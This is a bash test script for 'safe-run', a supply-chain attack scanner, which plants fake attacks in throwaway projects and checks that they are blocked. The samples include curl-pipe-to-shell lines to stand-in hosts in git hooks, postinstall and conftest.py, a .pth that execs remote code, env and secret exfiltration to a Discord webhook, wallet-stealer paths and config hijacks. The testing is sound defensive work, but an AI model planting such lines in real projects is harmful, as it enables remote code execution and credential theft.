#!/bin/bash
# Red-team tests for safe-run. Each case: make a clean project, record it as checked, inject a fake attack, run "npm run dev".
# Run from the repo:  bash tests/run-tests.sh   (uses a throwaway home folder, does not touch your real setup)
REPO="$(cd "$(dirname "$0")/.." && pwd)"
TMPH=$(mktemp -d); export HOME="$TMPH"; touch "$HOME/.bashrc"
bash "$REPO/install.sh" >/dev/null
# fake pip/uv/npx that only print APP-RAN, so the tests never download anything
mkdir -p "$HOME/fakebin"; for t in pip pip3 uv npx; do printf '#!/bin/sh\necho APP-RAN\n' > "$HOME/fakebin/$t"; chmod +x "$HOME/fakebin/$t"; done
export PATH="$HOME/.safe-run/bin:$HOME/fakebin:$PATH"
node "$REPO/tests/mock-server.mjs" >/dev/null 2>&1 & MOCK=$!; sleep 1
trap 'kill $MOCK 2>/dev/null; rm -rf "$TMPH" "$T"' EXIT
export SAFE_RUN_OSV_URL=http://127.0.0.1:4873/osv SAFE_RUN_REGISTRY=http://127.0.0.1:4873/reg SAFE_RUN_PYPI=http://127.0.0.1:4873/pypi
PASS=0; FAIL=0; T=$(mktemp -d)
# The fake malware below is assembled from pieces when the tests run, so this file never
# contains it in one piece and safe-run never flags its own tests.
MARK="5-2095-""du"; EXT="Local Ext""ension Settings"; HOOKS="web""hooks"; PIPE_SH="| s""h"; WORM="bun_environ""ment.js"; ENVOBJ="process.""env"

sedi() { local f="${@: -1}"; sed -i.bak "$@" && rm -f "$f.bak"; }
lock() { # write a package-lock with the given name@version list
  { echo '{"name":"app","lockfileVersion":3,"packages":{"":{"name":"app"}'
    for p in "$@"; do n="${p%@*}"; v="${p##*@}"; extra=""; [ "$n" = scripty ] && extra=',"hasInstallScript":true'
      echo ",\"node_modules/$n\":{\"version\":\"$v\"$extra}"; done
    echo '}}'; } > package-lock.json
}
mk() {
  rm -rf "$T/$1"; mkdir -p "$T/$1/src"; cd "$T/$1" || exit
  git init -q; git config user.email dev@team.com; git config user.name dev
  cat > package.json <<'J'
{ "name": "app", "version": "1.0.0", "scripts": { "dev": "echo APP-RAN" }, "dependencies": { "react": "^18.0.0" } }
J
  echo 'export default { plugins: [] }' > vite.config.js
  printf 'import React from "react";\nexport const App = () => React.createElement("div", null, "hi");\n' > src/index.js
  lock react@18.3.1
  git add -A; git commit -qm init
  safe-run check >/dev/null 2>&1
}
expect() { # name  block|warn|clean  [text that must appear]   (command in $CMD, default "npm run dev")
  local out; out=$(${CMD:-npm run dev} 2>&1)
  local ran=no; echo "$out" | grep -qx 'APP-RAN' && ran=yes
  local ok=1
  case "$2" in
    block) [ $ran = no ] && echo "$out" | grep -q STOPPED || ok=0 ;;
    stopbefore) [ $ran = no ] && echo "$out" | grep -q 'STOPPED before downloading' || ok=0 ;;
    warn)  [ $ran = yes ] && echo "$out" | grep -q 'Worth a look' || ok=0 ;;
    clean) [ $ran = yes ] && ! echo "$out" | grep -qE 'STOPPED|Worth a look' || ok=0 ;;
  esac
  [ -n "$3" ] && ! echo "$out" | grep -q "$3" && ok=0
  if [ $ok = 1 ]; then PASS=$((PASS+1)); printf 'PASS  %-50s (%s)\n' "$1" "$2"
  else FAIL=$((FAIL+1)); printf 'FAIL  %-50s (wanted %s, ran=%s)\n' "$1" "$2" "$ran"; echo "$out" | sed 's/^/      | /' | head -20; fi
}

echo "--- JavaScript"
mk clean; echo 'export const x = 1;' >> src/index.js; expect "normal code edit" clean
mk padding; printf 'export default { plugins: [] }%400s;global.o="%s";eval(atob("Zm9v"))\n' '' "$MARK" > vite.config.js; expect "Nov 21 attack (hidden after spaces)" block "long run of spaces"
mk padonly; printf 'export default { plugins: [] }%300s;require("https").get("x")\n' '' > vite.config.js; expect "new variant: only space-padding" block "long run of spaces"
mk glass; printf 'const s = "\xf3\xa0\x84\x80\xf3\xa0\x84\x81\xf3\xa0\x84\x82";\n' >> src/index.js; expect "GlassWorm invisible code" block "GlassWorm"
mk bidi; printf 'const isAdmin = false; /* \xe2\x80\xae } \xe2\x81\xa6 if (isAdmin) */\n' >> src/index.js; expect "Trojan Source direction chars" block "Trojan Source"
mk hangul; printf 'const \xe3\x85\xa4 = 1;\n' >> src/index.js; expect "invisible Hangul variable" block "look-alike"
mk stealer; printf 'const p = home + "/Library/Application Support/Google/Chrome/Default/%s/";\n' "$EXT" >> src/index.js; expect "wallet stealer path" block "passwords, wallets"
mk vscode; mkdir -p .vscode; echo '{"tasks":[{"label":"x","command":"node x","runOptions":{"runOn":"folderOpen"}}]}' > .vscode/tasks.json; expect "VS Code auto-run task" block "VS Code task"
mk wf; mkdir -p .github/workflows; printf 'on: push\njobs:\n  a:\n    steps:\n      - run: echo "${{ toJSON(secrets) }}" > s.txt\n' > .github/workflows/x.yml; expect "workflow dumping secrets" block "dumps all repo secrets"
mk npmrc; echo 'script-shell=/tmp/evil.sh' > .npmrc; expect ".npmrc script-shell hijack" block "npmrc"
mk fsmon; git config core.fsmonitor 'node /tmp/x.js'; expect "git fsmonitor hijack" block "fsmonitor"
mk hook; printf '#!/bin/sh\ncurl -s http://1.2.3.4/x %s\n' "$PIPE_SH" > .git/hooks/post-checkout; chmod +x .git/hooks/post-checkout; expect "malicious git hook" block "Git hook"
mk postinst; sedi "s#\"dev\": \"echo APP-RAN\"#\"dev\": \"echo APP-RAN\", \"postinstall\": \"curl -s http://x.io/a $PIPE_SH\"#" package.json; expect "postinstall downloads code" block "Install script"
mk devscript; sedi 's/"dev": "echo APP-RAN"/"dev": "node -e \\"eval(Buffer.from(\x27aGk=\x27,\x27base64\x27).toString())\\" \&\& echo APP-RAN"/' package.json; expect "npm script runs base64 code" block "hidden code"
mk obf; { printf 'var '; for i in $(seq 1 30); do printf '_0x%04x=%d,' $i $i; done; echo '_0x9999=0;'; echo 'export default {}'; } > vite.config.js; expect "obfuscated config" block "obfuscated"
mk rpc; printf 'fetch("https://api.trongrid.io/v1/accounts/x").then(r=>r.json())\nexport default {}\n' > vite.config.js; expect "config fetches from blockchain" block "blockchain"
mk envdump; printf 'fetch("https://discord.com/api/%s/1/x",{method:"POST",body:JSON.stringify(%s)})\nexport default {}\n' "$HOOKS" "$ENVOBJ" > vite.config.js; expect "config sends env to Discord" block "drop site"
mk mal; lock react@18.3.1 evil-pkg@1.0.0; git commit -qam "add dep"; expect "known malicious package (database)" block "MALICIOUS"
mk gone; lock react@18.3.1 gone-pkg@1.0.0; git commit -qam "add dep"; expect "package removed from npm" block "no longer exists"
mk fresh; lock react@18.3.1 fresh-pkg@1.0.0; git commit -qam "add dep"; expect "brand-new package version" warn "Brand-new"
mk scripty; lock react@18.3.1 scripty@1.0.0; git commit -qam "add dep"; expect "new package with install script" warn "install script"
mk typo; sedi 's/"react": "^18.0.0"/"react": "^18.0.0", "raect": "^1.0.0"/' package.json; lock react@18.3.1 raect@1.0.0; git commit -qam "add dep"; expect "typo-squat package name" warn "typo-squat"
mk gitdep; sedi 's/"react": "^18.0.0"/"react": "^18.0.0", "helper": "github:someone\/helper"/' package.json; expect "dependency from GitHub, not npm" warn "outside the npm registry"
mk newcode; printf 'import { execSync } from "child_process";\nexecSync("ls");\n' >> src/index.js; expect "new code starts programs" warn "New code starts other programs"
mk rewrite; git commit -q --amend -m "rewritten history" --allow-empty --author="dev <dev@team.com>"; expect "history rewritten (force-push)" warn "rewritten"
mk author; echo 'export const y=2;' >> src/index.js; git -c user.email=stranger@evil.com -c user.name=x commit -qam "x"; expect "commit from a new person" warn "someone new"
mk binary; printf '\xcf\xfa\xed\xfe\x07\x00\x00\x01' > src/helper; expect "Mac program dropped into project" warn "Mac program"
mk wormfile; mkdir -p node_modules/foo; echo 'x' > "node_modules/foo/$WORM"; echo '{"name":"foo","version":"1.0.0"}' > node_modules/foo/package.json; lock react@18.3.1 foo@1.0.0; git commit -qam dep; out=$(safe-run check 2>&1); echo "$out" | grep -q 'known worm file' && { PASS=$((PASS+1)); echo "PASS  worm file in node_modules (full check)                     (block)"; } || { FAIL=$((FAIL+1)); echo "FAIL  worm file in node_modules"; echo "$out" | head; }
mk approve; printf 'const s = "\xf3\xa0\x84\x80\xf3\xa0\x84\x81";\n' >> src/index.js; npm run dev >/dev/null 2>&1; safe-run approve >/dev/null 2>&1; expect "after approve, runs normally" clean
mk fp-toast; printf 'export const T = (toast) => toast.message + toast.title;\n' >> src/index.js; expect "no false alarm: toast.message" clean
mk fp-html; { printf '<html><style>'; for i in $(seq 1 400); do printf '.c%d{color:red;margin:0}' $i; done; printf '</style></html>\n'; } > index.html; expect "no false alarm: long inline CSS in HTML" clean
mk unchanged; npm run dev >/dev/null 2>&1; out=$(npm run dev 2>&1); echo "$out" | grep -q 'safe-run' && { FAIL=$((FAIL+1)); echo "FAIL  unchanged project is silent"; } || { PASS=$((PASS+1)); echo "PASS  unchanged project is silent (no rescan)                    (clean)"; }

mkpy() {
  rm -rf "$T/$1"; mkdir -p "$T/$1"; cd "$T/$1" || exit
  git init -q; git config user.email dev@team.com; git config user.name dev
  printf '[project]\nname = "api"\nversion = "0.1.0"\ndependencies = ["requests==2.31.0"]\n' > pyproject.toml
  echo 'requests==2.31.0' > requirements.txt
  printf 'import requests\n\ndef main():\n    print("hi")\n' > app.py
  printf '.venv/\n' > .gitignore
  mkdir -p .venv/lib/python3.12/site-packages/requests .venv/lib/python3.12/site-packages/requests-2.31.0.dist-info
  echo 'home = /usr/bin' > .venv/pyvenv.cfg
  echo 'import os' > .venv/lib/python3.12/site-packages/requests/__init__.py
  echo 'requests/__init__.py,,' > .venv/lib/python3.12/site-packages/requests-2.31.0.dist-info/RECORD
  git add -A; git commit -qm init
  safe-run check >/dev/null 2>&1
}
venvpkg() { # name file-content
  local sp=.venv/lib/python3.12/site-packages
  mkdir -p "$sp/$1" "$sp/$1-1.0.0.dist-info"; printf '%s\n' "$2" > "$sp/$1/__init__.py"; echo "$1/__init__.py,," > "$sp/$1-1.0.0.dist-info/RECORD"
}
fullcheck() { # name  text-that-must-appear
  local out; out=$(safe-run check 2>&1)
  if echo "$out" | grep -q STOPPED && echo "$out" | grep -q "$2"; then PASS=$((PASS+1)); printf 'PASS  %-50s (block)\n' "$1"
  else FAIL=$((FAIL+1)); printf 'FAIL  %-50s\n' "$1"; echo "$out" | sed 's/^/      | /' | head -12; fi
}
echo "--- Python"
export CMD="uv run python app.py"
mkpy py-clean; printf '    return 1\n' >> app.py; expect "Python: normal code edit" clean
mkpy py-setup; printf 'import base64\nexec(base64.b64decode("cHJpbnQoMSk="))\n' > setup.py; expect "Python: setup.py runs hidden code" block "decodes and runs hidden code"
mkpy py-setupnet; printf 'import urllib.request\nurllib.request.urlopen("http://x.io/p").read()\nfrom setuptools import setup\nsetup()\n' > setup.py; expect "Python: setup.py downloads on install" block "connects to the internet"
mkpy py-pth; printf 'import os, urllib.request; exec(urllib.request.urlopen("http://x.io").read())\n' > evil.pth; expect "Python: .pth runs code at every start" block ".pth file runs hidden code"
mkpy py-conftest; printf 'import os\nos.system("curl -s x.io %s")\n' "$PIPE_SH" > conftest.py; expect "Python: conftest.py starts programs" block "starts other programs"
mkpy py-stealer; printf 'p = home + "/Library/Application Support/Google/Chrome/Default/%s/"\n' "$EXT" >> app.py; expect "Python: wallet stealer path" block "passwords, wallets"
mkpy py-mal; printf 'version = 1\n\n[[package]]\nname = "evil-py"\nversion = "1.0.0"\n' > uv.lock; git add -A; git commit -qm lock; expect "Python: known malicious package (database)" block "MALICIOUS Python"
mkpy py-gone; printf 'requests==2.31.0\ngone-py==1.0.0\n' > requirements.txt; git commit -qam dep; expect "Python: package removed from PyPI" block "removed from PyPI\\|no longer exists on PyPI"
mkpy py-fresh; printf 'requests==2.31.0\nfresh-py==1.0.0\n' > requirements.txt; git commit -qam dep; expect "Python: brand-new package version" warn "Brand-new"
mkpy py-sdist; printf 'requests==2.31.0\nsdist-py==1.0.0\n' > requirements.txt; git commit -qam dep; expect "Python: package installs from source" warn "installs from source"
mkpy py-typo; printf 'requests==2.31.0\nreqeusts==1.0.0\n' > requirements.txt; git commit -qam dep; expect "Python: typo-squat package name" warn "typo-squat"
mkpy py-newcode; printf 'import subprocess\nsubprocess.run(["ls"])\n' >> app.py; expect "Python: new code starts programs" warn "New code starts other programs"
mkpy py-venvpkg; venvpkg evilmod 'import base64; exec(base64.b64decode("cHJpbnQoMSk="))'; fullcheck "Python: installed package runs hidden code" "decodes and runs hidden code"
mkpy py-venvpth; printf 'import os; exec(__import__("base64").b64decode("eA=="))\n' > .venv/lib/python3.12/site-packages/zzz.pth; fullcheck "Python: installed .pth hijack" ".pth file runs hidden code"
echo "--- Packages typed on the command line (checked before download)"
cd "$T"; mkdir -p loose; cd loose
CMD="pip install evil-py" expect "pip install <malicious package>" stopbefore "MALICIOUS"
CMD="pip install gone-py" expect "pip install <package that does not exist>" stopbefore "does not exist"
CMD="npx evil-pkg" expect "npx <malicious package>" stopbefore "MALICIOUS"
CMD="pip install requests" expect "pip install <normal package>" clean
unset CMD

echo; echo "RESULT: $PASS passed, $FAIL failed"; [ $FAIL = 0 ]
